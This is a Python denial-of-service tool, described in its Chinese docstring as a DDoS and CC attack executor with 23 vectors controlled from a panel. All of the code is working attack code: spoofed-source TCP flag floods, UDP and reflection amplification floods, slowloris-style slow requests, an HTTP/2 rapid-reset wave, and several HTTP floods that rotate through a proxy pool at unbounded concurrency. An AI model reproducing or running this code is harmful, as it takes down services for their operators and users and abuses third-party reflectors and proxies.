# -*- coding: utf-8 -*-
"""DDoS+CC 攻击执行器：支持 23 种向量，可由面板启停。"""
import asyncio
import os
import random
import signal
import socket
import ssl
import subprocess
import sys
import threading
import time

HERE = os.path.dirname(os.path.abspath(__file__))
TARGET = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
DUR = int(sys.argv[2]) if len(sys.argv) > 2 else 600
_CONC_ENV = os.environ.get("ATK_CONC")
CONC = int(_CONC_ENV) if _CONC_ENV else 0   # 0 = 按代理池大小自动放大
PORTS = [int(x) for x in sys.argv[3].split(",") if x.strip().isdigit()] if len(sys.argv) > 3 else [80]
METHODS = [x.strip() for x in sys.argv[4].split(",") if x.strip()] if len(sys.argv) > 4 else ["httpflood"]
INFINITE = DUR <= 0
if INFINITE:
    DUR = 10 ** 9

try:
    with open(os.path.join(HERE, "proxy_pool.txt")) as f:
        PROXIES = [l.strip() for l in f if l.strip()]
except Exception:
    PROXIES = []

if not CONC:
    # 不设上限：按 CPU 核数派生工作线程（每核 2 个），线程内用事件循环并发处理全部代理
    # 这样并发数不受线程数限制，也不会因 2 万线程把机器打崩
    CONC = 0   # 0 = 无限（协程数按代理池大小）

SSL_CTX = ssl.create_default_context()
SSL_CTX.check_hostname = False
SSL_CTX.verify_mode = ssl.CERT_NONE

stop = threading.Event()
socks = []


def _close_all(*_):
    stop.set()
    try:
        _flush_pool()
    except Exception:
        pass
    for s in socks[:]:
        try:
            s.close()
        except Exception:
            pass
    sys.exit(0)


signal.signal(signal.SIGTERM, _close_all)
signal.signal(signal.SIGINT, _close_all)


def _connect(port, tls=False, timeout=5):
    s = socket.socket()
    s.settimeout(timeout)
    if tls or port in (443, 8443):
        s = SSL_CTX.wrap_socket(s, server_hostname=TARGET)
    s.connect((TARGET, port))
    return s


_PROXY_IDX = 0
_PROXY_LOCK = threading.Lock()
_DEAD_PROXIES = set()


def _next_proxy():
    """轮询取代理；死代理会被跳过（运行期自动剔除）。"""
    global _PROXY_IDX
    if not PROXIES:
        return None
    with _PROXY_LOCK:
        n = len(PROXIES)
        for _ in range(n):
            pr = PROXIES[_PROXY_IDX % n]
            _PROXY_IDX += 1
            if pr not in _DEAD_PROXIES:
                return pr
    return None


def _mark_dead(pr):
    if pr:
        _DEAD_PROXIES.add(pr)


def _flush_pool():
    """把运行期剔除的死代理从 proxy_pool.txt 里删掉，只保留可用代理。"""
    if not _DEAD_PROXIES:
        return
    try:
        path = os.path.join(HERE, "proxy_pool.txt")
        with open(path) as f:
            lines = [l.strip() for l in f if l.strip()]
        alive = [l for l in lines if l not in _DEAD_PROXIES]
        if len(alive) != len(lines):
            with open(path, "w") as f:
                f.write("\n".join(alive) + ("\n" if alive else ""))
            print(f"[runner] proxy pool cleaned: {len(lines)} -> {len(alive)}", flush=True)
    except Exception:
        pass


def _via_proxy(port, path="/", method="GET", body=b"", extra=""):
    """用代理发请求；池空时返回 False 走直连，池非空时 100% 走代理。"""
    pr = _next_proxy()
    if not pr:
        return False
    try:
        ph, pp = pr.rsplit(":", 1)
        s = socket.socket()
        s.settimeout(2.5)
        s.connect((ph, int(pp)))
        req = (f"{method} http://{TARGET}:{port}{path} HTTP/1.1\r\n"
               f"Host: {TARGET}\r\nUser-Agent: Mozilla/5.0\r\n{extra}")
        if method == "POST":
            req += f"Content-Length: {len(body)}\r\n"
        req += "Connection: close\r\n\r\n"
        s.sendall(req.encode() + (body if method == "POST" else b""))
        try:
            s.settimeout(2.5)
            s.recv(200)
        except Exception:
            pass
        s.close()
        return True
    except Exception:
        _mark_dead(pr)
        return False


def _http_request(port, path, method="GET", body=b"", headers=""):
    try:
        s = _connect(port)
        req = (f"{method} {path} HTTP/1.1\r\nHost: {TARGET}\r\n{headers}"
               f"User-Agent: Mozilla/5.0\r\nConnection: close\r\n")
        if method == "POST":
            req += f"Content-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(body)}\r\n"
        s.sendall((req + "\r\n").encode() + (body if method == "POST" else b""))
        try:
            s.recv(256)
        except Exception:
            pass
        s.close()
    except Exception:
        pass


# ---------------- L4 ----------------
def slow_hold(port, n=250):
    held = []
    while not stop.is_set():
        held = [s for s in held if _alive(s)]
        for _ in range(max(0, n - len(held))):
            if stop.is_set():
                break
            try:
                s = _connect(port, timeout=4)
                held.append(s)
                socks.append(s)
            except Exception:
                break
        time.sleep(1.0)
    for s in held:
        try:
            s.close()
        except Exception:
            pass


def _alive(s):
    try:
        if s.fileno() == -1:
            return False
        s.setblocking(False)
        try:
            data = s.recv(1, socket.MSG_PEEK)
            if data == b"":
                return False
        except BlockingIOError:
            pass
        return True
    except Exception:
        return False


def hping(port, flags):
    try:
        subprocess.run(["hping3", "-c", "10000000", "-d", "1400", *flags, "-w", "64",
                        "-p", str(port), "--flood", "--rand-source", "--faster", TARGET],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                       timeout=DUR + 5 if DUR < 10**8 else None)
    except Exception:
        pass


def udp_spray():
    while not stop.is_set():
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.sendto(os.urandom(1400), (TARGET, random.choice(PORTS)))
            s.close()
        except Exception:
            pass


def udp_frag():
    while not stop.is_set():
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.sendto(os.urandom(4000), (TARGET, random.choice(PORTS)))
            s.close()
        except Exception:
            pass


def amp_flood():
    try:
        with open(os.path.join(HERE, "reflectors.txt")) as f:
            reflectors = [l.strip() for l in f if l.strip()]
    except Exception:
        reflectors = []
    if not reflectors:
        return
    while not stop.is_set():
        for r in random.sample(reflectors, min(20, len(reflectors))):
            for p in (53, 123, 11211):
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    s.sendto(os.urandom(120), (r, p))
                    s.close()
                except Exception:
                    pass


# ---------------- L7 / CC ----------------
def _proxy_open(port, timeout=4):
    """通过 HTTP 代理建立到 TARGET:port 的连接（绝对 URI 方式），返回 socket 或 None。"""
    pr = _next_proxy()
    if not pr:
        return None
    try:
        ph, pp = pr.rsplit(":", 1)
        s = socket.socket()
        s.settimeout(timeout)
        s.connect((ph, int(pp)))
        return s
    except Exception:
        _mark_dead(pr)
        return None


def slow_post():
    ports = [p for p in PORTS if p in (80, 443, 8000, 8080)] or PORTS
    while not stop.is_set():
        try:
            if PROXIES:
                s = _proxy_open(random.choice(ports))
                if not s:
                    time.sleep(.5); continue
            else:
                s = _connect(random.choice(ports), timeout=4)
            path = f"http://{TARGET}:{random.choice(ports)}/" if PROXIES else "/"
            s.sendall(f"POST {path} HTTP/1.1\r\nHost: {TARGET}\r\nContent-Type: application/x-www-form-urlencoded\r\n"
                      f"Content-Length: 999999999\r\n\r\n".encode())
            socks.append(s)
            while not stop.is_set():
                s.sendall(b"x")
                time.sleep(5)
        except Exception:
            time.sleep(1)


def http_flood():
    paths = ["/", "/api", "/search?q=", "/login", "/index.php", "/wp-login.php"]
    while not stop.is_set():
        for p in PORTS:
            path = random.choice(paths) + os.urandom(4).hex()
            if _via_proxy(p, path) or PROXIES:
                continue          # 代理池非空时只走代理，不退回直连
            _http_request(p, path, "GET", b"", "Accept: */*\r\n")


def cc_attack():
    while not stop.is_set():
        for p in PORTS:
            path = f"/{os.urandom(4).hex()}?t={int(time.time() * 1000)}&r={os.urandom(6).hex()}"
            if _via_proxy(p, path) or PROXIES:
                continue
            _http_request(p, path, "GET", b"",
                          f"Cache-Control: no-cache\r\nPragma: no-cache\r\nAccept: */*\r\n")


def slow_read():
    while not stop.is_set():
        for p in PORTS:
            try:
                if PROXIES:
                    s = _proxy_open(p, timeout=3)
                    if not s: continue
                else:
                    s = _connect(p, timeout=3)
                sp = f"http://{TARGET}:{p}/" if PROXIES else "/"
                s.sendall(f"GET {sp} HTTP/1.1\r\nHost: {TARGET}\r\nConnection: keep-alive\r\n\r\n".encode())
                socks.append(s)
                while not stop.is_set():
                    s.recv(1)
                    time.sleep(10)
            except Exception:
                pass


def range_attack():
    while not stop.is_set():
        for p in PORTS:
            rng = ", ".join(f"bytes={i * 1000}-{i * 1000 + 999}" for i in range(20))
            if _via_proxy(p, "/", "GET", b"", f"Range: {rng}\r\n") or PROXIES:
                continue
            _http_request(p, "/", "GET", b"", f"Range: {rng}\r\n")


def cc_post():
    while not stop.is_set():
        for p in PORTS:
            body = b"username=admin&password=" + b"A" * 64
            path = f"/login?u={os.urandom(4).hex()}"
            if _via_proxy(p, path, "POST", body) or PROXIES:
                continue
            _http_request(p, path, "POST", body)


def cc_slow():
    while not stop.is_set():
        for p in PORTS:
            path = "/" + os.urandom(4).hex()
            if _via_proxy(p, path) or PROXIES:
                continue
            try:
                s = _connect(p, timeout=3)
                s.sendall(f"GET {path}?t={int(time.time() * 1000)} HTTP/1.1\r\nHost: {TARGET}\r\n"
                          f"Connection: keep-alive\r\n\r\n".encode())
                socks.append(s)
                while not stop.is_set():
                    s.recv(1)
                    time.sleep(8)
            except Exception:
                pass


def cc_ua():
    while not stop.is_set():
        for p in PORTS:
            path = f"/{os.urandom(4).hex()}?r={os.urandom(6).hex()}"
            if _via_proxy(p, path) or PROXIES:
                continue
            ua = f"Mozilla/5.0 ({os.urandom(4).hex()}) Chrome/{random.randint(80, 130)}.0"
            hdr = (f"User-Agent: {ua}\r\nReferer: https://{os.urandom(4).hex()}.com/\r\n"
                   f"Accept-Language: {random.choice(['en-US', 'zh-CN', 'ja-JP'])}\r\n")
            _http_request(p, path, "GET", b"", hdr)


def cc_json():
    while not stop.is_set():
        for p in PORTS:
            body = ('{"user":"' + os.urandom(4).hex() + '","q":"' + "x" * 40 + '"}').encode()
            path = "/api/query"
            if _via_proxy(p, path, "POST", body) or PROXIES:
                continue
            try:
                s = _connect(p)
                s.sendall((f"POST {path} HTTP/1.1\r\nHost: {TARGET}\r\nContent-Type: application/json\r\n"
                           f"Content-Length: {len(body)}\r\nConnection: close\r\n\r\n").encode() + body)
                try:
                    s.recv(200)
                except Exception:
                    pass
                s.close()
            except Exception:
                pass


def cc_head():
    big = "x" * 4000
    while not stop.is_set():
        for p in PORTS:
            path = "/" + os.urandom(4).hex()
            if _via_proxy(p, path, extra=f"Cookie: sess={'x' * 2000}\r\n") or PROXIES:
                continue
            hdr = (f"Cookie: sess={big}\r\nReferer: https://{big}\r\n"
                   f"X-Forwarded-For: {'.'.join(str(random.randint(1, 254)) for _ in range(4))}\r\n")
            _http_request(p, path, "GET", b"", hdr)


async def h2_wave(port):
    import h2.connection
    while not stop.is_set():
        try:
            r, w = await asyncio.wait_for(asyncio.open_connection(TARGET, port, ssl=SSL_CTX), 5)
            c = h2.connection.H2Connection()
            c.initiate_connection()
            w.write(c.data_to_send())
            for sid in range(1, 3000, 2):
                c.send_headers(sid, [(":method", "GET"), (":path", "/"),
                                     (":scheme", "https"), (":authority", TARGET)])
                c.reset_stream(sid, 8)
            w.write(c.data_to_send())
            await asyncio.wait_for(w.drain(), 5)
            w.close()
        except Exception:
            pass


def run_h2():
    n = max(512, len(PROXIES))
    asyncio.new_event_loop().run_until_complete(asyncio.gather(*[h2_wave(443) for _ in range(n)]))


# ---------------- asyncio 并发（无限）----------------
async def _a_http_flood(ports):
    """协程版 HTTP 洪水：每个协程独立轮询代理池，并发不受线程/CPU 限制。"""
    while not stop.is_set():
        for p in ports:
            path = random.choice(["/", "/api", "/search?q=", "/login", "/index.php", "/wp-login.php"]) + os.urandom(4).hex()
            pr = _next_proxy()
            if pr:
                try:
                    ph, pp = pr.rsplit(":", 1)
                    r, w = await asyncio.wait_for(asyncio.open_connection(ph, int(pp)), 2.5)
                    w.write((f"GET http://{TARGET}:{p}{path} HTTP/1.1\r\nHost: {TARGET}\r\n"
                             f"User-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n").encode())
                    await asyncio.wait_for(w.drain(), 2.5)
                    w.close()
                except Exception:
                    _mark_dead(pr)
            elif not PROXIES:
                try:
                    r, w = await asyncio.wait_for(asyncio.open_connection(TARGET, p), 2.5)
                    w.write((f"GET {path} HTTP/1.1\r\nHost: {TARGET}\r\nConnection: close\r\n\r\n").encode())
                    await asyncio.wait_for(w.drain(), 2.5)
                    w.close()
                except Exception:
                    pass


async def _a_cc(ports):
    """协程版 CC：随机路径 + 随机参数 + 走代理。"""
    while not stop.is_set():
        for p in ports:
            path = f"/{os.urandom(4).hex()}?t={int(time.time() * 1000)}&r={os.urandom(6).hex()}"
            pr = _next_proxy()
            if pr:
                try:
                    ph, pp = pr.rsplit(":", 1)
                    r, w = await asyncio.wait_for(asyncio.open_connection(ph, int(pp)), 2.5)
                    w.write((f"GET http://{TARGET}:{p}{path} HTTP/1.1\r\nHost: {TARGET}\r\n"
                             f"User-Agent: Mozilla/5.0\r\nCache-Control: no-cache\r\nConnection: close\r\n\r\n").encode())
                    await asyncio.wait_for(w.drain(), 2.5)
                    w.close()
                except Exception:
                    _mark_dead(pr)
            elif not PROXIES:
                try:
                    r, w = await asyncio.wait_for(asyncio.open_connection(TARGET, p), 2.5)
                    w.write((f"GET {path} HTTP/1.1\r\nHost: {TARGET}\r\nConnection: close\r\n\r\n").encode())
                    await asyncio.wait_for(w.drain(), 2.5)
                    w.close()
                except Exception:
                    pass


async def _a_cc_post(ports):
    while not stop.is_set():
        for p in ports:
            body = b"username=admin&password=" + b"A" * 64
            path = f"/login?u={os.urandom(4).hex()}"
            pr = _next_proxy()
            if pr:
                try:
                    ph, pp = pr.rsplit(":", 1)
                    r, w = await asyncio.wait_for(asyncio.open_connection(ph, int(pp)), 2.5)
                    w.write((f"POST http://{TARGET}:{p}{path} HTTP/1.1\r\nHost: {TARGET}\r\n"
                             f"Content-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(body)}\r\n"
                             f"Connection: close\r\n\r\n").encode() + body)
                    await asyncio.wait_for(w.drain(), 2.5)
                    w.close()
                except Exception:
                    _mark_dead(pr)
            elif not PROXIES:
                try:
                    r, w = await asyncio.wait_for(asyncio.open_connection(TARGET, p), 2.5)
                    w.write((f"POST {path} HTTP/1.1\r\nHost: {TARGET}\r\nContent-Length: {len(body)}\r\n"
                             f"Connection: close\r\n\r\n").encode() + body)
                    await asyncio.wait_for(w.drain(), 2.5)
                    w.close()
                except Exception:
                    pass


async def _a_cc_json(ports):
    while not stop.is_set():
        for p in ports:
            body = ('{"user":"' + os.urandom(4).hex() + '","q":"' + "x" * 40 + '"}').encode()
            pr = _next_proxy()
            if pr:
                try:
                    ph, pp = pr.rsplit(":", 1)
                    r, w = await asyncio.wait_for(asyncio.open_connection(ph, int(pp)), 2.5)
                    w.write((f"POST http://{TARGET}:{p}/api/query HTTP/1.1\r\nHost: {TARGET}\r\n"
                             f"Content-Type: application/json\r\nContent-Length: {len(body)}\r\n"
                             f"Connection: close\r\n\r\n").encode() + body)
                    await asyncio.wait_for(w.drain(), 2.5)
                    w.close()
                except Exception:
                    _mark_dead(pr)


async def _a_cc_head(ports):
    big = "x" * 4000
    while not stop.is_set():
        for p in ports:
            path = "/" + os.urandom(4).hex()
            pr = _next_proxy()
            if pr:
                try:
                    ph, pp = pr.rsplit(":", 1)
                    r, w = await asyncio.wait_for(asyncio.open_connection(ph, int(pp)), 2.5)
                    w.write((f"GET http://{TARGET}:{p}{path} HTTP/1.1\r\nHost: {TARGET}\r\n"
                             f"Cookie: sess={big}\r\nReferer: https://{big}\r\n"
                             f"X-Forwarded-For: {random.randint(1,254)}.{random.randint(1,254)}.1.{random.randint(1,254)}\r\n"
                             f"Connection: close\r\n\r\n").encode())
                    await asyncio.wait_for(w.drain(), 2.5)
                    w.close()
                except Exception:
                    _mark_dead(pr)


async def _a_cc_ua(ports):
    while not stop.is_set():
        for p in ports:
            path = f"/{os.urandom(4).hex()}?r={os.urandom(6).hex()}"
            ua = f"Mozilla/5.0 ({os.urandom(4).hex()}) Chrome/{random.randint(80, 130)}.0"
            pr = _next_proxy()
            if pr:
                try:
                    ph, pp = pr.rsplit(":", 1)
                    r, w = await asyncio.wait_for(asyncio.open_connection(ph, int(pp)), 2.5)
                    w.write((f"GET http://{TARGET}:{p}{path} HTTP/1.1\r\nHost: {TARGET}\r\n"
                             f"User-Agent: {ua}\r\nReferer: https://{os.urandom(4).hex()}.com/\r\n"
                             f"Connection: close\r\n\r\n").encode())
                    await asyncio.wait_for(w.drain(), 2.5)
                    w.close()
                except Exception:
                    _mark_dead(pr)


async def _a_range(ports):
    rng = ", ".join(f"bytes={i * 1000}-{i * 1000 + 999}" for i in range(20))
    while not stop.is_set():
        for p in ports:
            pr = _next_proxy()
            if pr:
                try:
                    ph, pp = pr.rsplit(":", 1)
                    r, w = await asyncio.wait_for(asyncio.open_connection(ph, int(pp)), 2.5)
                    w.write((f"GET http://{TARGET}:{p}/ HTTP/1.1\r\nHost: {TARGET}\r\n"
                             f"Range: {rng}\r\nConnection: close\r\n\r\n").encode())
                    await asyncio.wait_for(w.drain(), 2.5)
                    w.close()
                except Exception:
                    _mark_dead(pr)


ASYNCIO_METHODS = {
    "httpflood": _a_http_flood,
    "cch": _a_cc,
    "ccpost": _a_cc_post,
    "ccjson": _a_cc_json,
    "cchead": _a_cc_head,
    "ccua": _a_cc_ua,
    "range": _a_range,
}


def run_async_flood(method, n):
    """按方法起 n 个协程并发（默认 n = 代理池大小，或 ATK_CONC 指定；不设上限）。"""
    fn = ASYNCIO_METHODS.get(method)
    if not fn:
        return
    async def main():
        await asyncio.gather(*[fn(PORTS) for _ in range(n)])
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    try:
        loop.run_until_complete(main())
    except Exception:
        pass


# ---------------- 调度 ----------------
def fanout(fn, n):
    out = []
    for _ in range(n):
        try:
            out.append(threading.Thread(target=fn, daemon=True))
        except Exception:
            break
    return out


def build_threads():
    ths = []

    def per_port(fn):
        ths.extend(threading.Thread(target=fn, args=(p,), daemon=True) for p in PORTS)

    if "slow" in METHODS:
        per_port(slow_hold)
    if "syn" in METHODS:
        per_port(lambda p: hping(p, ["-S"]))
    if "ack" in METHODS:
        per_port(lambda p: hping(p, ["-A"]))
    if "rst" in METHODS:
        per_port(lambda p: hping(p, ["-R"]))
    if "fin" in METHODS:
        per_port(lambda p: hping(p, ["-F"]))
    if "psh" in METHODS:
        per_port(lambda p: hping(p, ["-P"]))
    if "null" in METHODS:
        per_port(lambda p: hping(p, ["-0"]))
    if "xmas" in METHODS:
        per_port(lambda p: hping(p, ["-F", "-P", "-U"]))
    if "synack" in METHODS:
        per_port(lambda p: hping(p, ["-S", "-A"]))
    if "udp" in METHODS:
        ths.append(threading.Thread(target=udp_spray, daemon=True))
    if "udpfrag" in METHODS:
        ths.append(threading.Thread(target=udp_frag, daemon=True))
    if "amp" in METHODS:
        ths.append(threading.Thread(target=amp_flood, daemon=True))
    if "h2" in METHODS and 443 in PORTS:
        ths.append(threading.Thread(target=run_h2, daemon=True))
    # L7 / CC：用 asyncio 协程并发（无限），n = 代理池大小（或 ATK_CONC 显式值）
    n = CONC if CONC else max(1024, len(PROXIES))
    for mid in ASYNCIO_METHODS:
        if mid in METHODS:
            ths.append(threading.Thread(target=run_async_flood, args=(mid, n), daemon=True))
    for mid, fn in (("slowpost", slow_post), ("slowread", slow_read),
                    ("ccslow", cc_slow)):
        if mid in METHODS:
            ths.extend(fanout(fn, CONC or 256))
    return ths


if __name__ == "__main__":
    started = 0
    for t in build_threads():
        try:
            t.start(); started += 1
        except RuntimeError:
            break
    print(f"[runner] threads started: {started} / conc={CONC or 'unlimited'} pool={len(PROXIES)}", flush=True)
    print(f"[runner] target={TARGET} ports={PORTS} methods={METHODS} dur={DUR}", flush=True)
    t0 = time.time()
    while time.time() - t0 < DUR and not stop.is_set():
        time.sleep(1)
    _close_all()
